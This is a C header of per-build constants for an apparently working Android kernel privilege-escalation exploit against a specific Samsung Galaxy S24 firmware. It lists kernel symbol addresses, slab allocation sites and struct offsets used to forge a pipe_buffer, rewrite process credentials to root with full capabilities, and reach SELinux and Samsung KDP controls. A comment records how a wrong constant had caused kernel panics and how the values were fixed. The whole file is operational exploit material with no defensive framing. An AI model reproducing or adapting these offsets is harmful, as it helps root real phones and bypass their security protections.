/*
 * offsets.h -- per-build constants for the CVE-2026-98260 (SamTimer) payload.
 *
 * Device: Samsung Galaxy S24 (SM-S921E / e1q / Snapdragon 8 Gen 3 / SM8650)
 * Kernel: 6.1.162-android14-11-34343818-abS921EXXS3DZK1
 * Firmware: S921EXXS3DZK1 (One UI 9.0 / Android 17, security patch 2026-11-05)
 * Source: boot.img of the AP package, built 2026-11-18 07:28:06 UTC (clang 17.0.2)
 * Image sha256: 51eb41928a15d473fe7bc540677760acfd92dcd98b854426ed9a0c277538928d
 *
 * Derived from the device's vmlinux (kallsyms via vmlinux-to-elf, 103,783
 * symbols) + the .BTF blob embedded in the Image.  Symbol recovery was
 * validated against the runtime: anon_pipe_buf_ops resolves to the ops value
 * seen in a real run.log for slide 0x1d001c.
 *
 * Relation to the EZIF/EZJ1 profile
 * ---------------------------------
 * All .data symbols and every struct layout are IDENTICAL to the 6.1.162
 * EZIF build (BTF-verified field by field).  Only four .text addresses moved,
 * and by exactly +0x1c -- the same pattern the repo recorded for EZK1
 * ("三处调用点 +0x1c"), whose kernel (Nov 9) is a *different* rebuild than this
 * one (Nov 18).  The three call sites shift; the task site does not.
 *
 * Why the old profile rebooted the phone
 * --------------------------------------
 * The shipped 6.1.162 payload had CRED_SITE_STATIC = prepare_creds+0x4 (the
 * function's own prologue), not the kmem_cache_alloc return address.  The
 * timer site is discovered dynamically, so a wrong constant does not fail at
 * that point: g_slide = site0 - STATIC_TIMER_SITE silently produced a bogus
 * slide (0x1c0018 where the real one was 0x1d001c), and every address derived
 * from it was off.  Run log evidence: credscan printed site_low=0xb5324, which
 * is exactly what the *wrong* constant + slide produces (correct: 0xb5340).
 * The bad slide then built the fake pipe_buffer with a garbage ->ops, and the
 * next pipe operation panicked at pipe_inode_info+0xa8.
 */
#ifndef OFFSETS_H_S921E_DZK1
#define OFFSETS_H_S921E_DZK1

/* do_timer_create+0xa4 bl kmem_cache_alloc -> return ...19395c */
#define STATIC_TIMER_SITE        0xffffffc00819395cULL
#define TIMER_SITE_LOW21         0x19395cULL
#define TIMER_ALLOC              0x108ULL   /* sizeof(k_itimer), BTF */

/* prepare_creds+0x1c bl kmem_cache_alloc -> return ...0e5324 */
#define CRED_SITE_STATIC         0xffffffc0080e5324ULL
#define CRED_REQ                 0xb0ULL    /* sizeof(cred), BTF */
#define CRED_ALLOC               0xc0ULL    /* HWCACHE_ALIGN */
#define CRED_ALLOC_KDP           0xd0ULL    /* KDP-tracked cred slab */

/* dup_task_struct+0x50 bl kmem_cache_alloc_node -> return ...0ac27c (unchanged) */
#define TASK_SITE_STATIC         0xffffffc0080ac27cULL
#define TASK_ALLOC_LOW21         0xac27cULL
#define TASK_ALLOC_BYTES         0x12c0ULL  /* sizeof(task_struct), BTF */

/* call_usermodehelper_exec_work @ ...0d3bfc (EZIF was 0xd3be0) */
#define UMH_EXEC_WORK_STATIC     0xffffffc0080d3bfcULL

/* kallsyms (link-time) -- all identical to EZIF, delta 0x0 */
#define SELINUX_STATE_STATIC     0xffffffc00a542618ULL
#define PANIC_ON_WARN_STATIC     0xffffffc00a25ac08ULL
#define KDP_ENABLE_STATIC        0xffffffc0097c5f18ULL
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc00a25ac60ULL
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00922ad50ULL
#define CREDS_FAST_HASH_STATIC   0xffffffc00a5c6d08ULL
#define ROOT_USER_STATIC         0xffffffc00a280ac0ULL
#define INIT_USER_NS_STATIC      0xffffffc00a280830ULL
#define INIT_UCOUNTS_STATIC      0xffffffc00a282298ULL
#define INIT_GROUPS_STATIC       0xffffffc00a281de0ULL

/* VA layout */
#define KERNEL_VA_BASE           0xffffffc008000000ULL
#define LINEAR_MAP_BASE          0xffffff7f80000000ULL
#define VMEMMAP_BASE             0xfffffffe00000000ULL
#define MEMSTART_ADDR            0x80000000ULL
/* unverified on this device: the template value is Exynos-derived; RMS_PHYS_SCAN
 * discovers the real base at runtime by read-only validation before any write. */
#define KERNEL_PHYS_LOAD         0xa8000000ULL

/* struct field offsets: identical to the EZIF 6.1.162 build (BTF-verified) */
#define STRUCT_PAGE_SIZE         0x40ULL
#define PIPE_INFO_BUF_OFF        0xa8      /* pipe_inode_info::bufs */
#define PIPE_BUF_FAKE_OFF        0x28      /* pipe_buffer is 0x28, BTF */
#define OFF_TASK_CRED            0x838ULL
#define OFF_TASK_LOGINUID        0x8f8ULL
#define CRED_UID_OFF             0x4ULL
#define CRED_SECUREBITS_OFF      0x24ULL
#define OFF_KITIMER_IT_SIGNAL    0x60ULL
#define OFF_SIGNAL_POSIX_CPUTIMERS 0x120ULL
#define FULLCAP                  0x1ffffffffffULL

#endif /* OFFSETS_H_S921E_DZK1 */
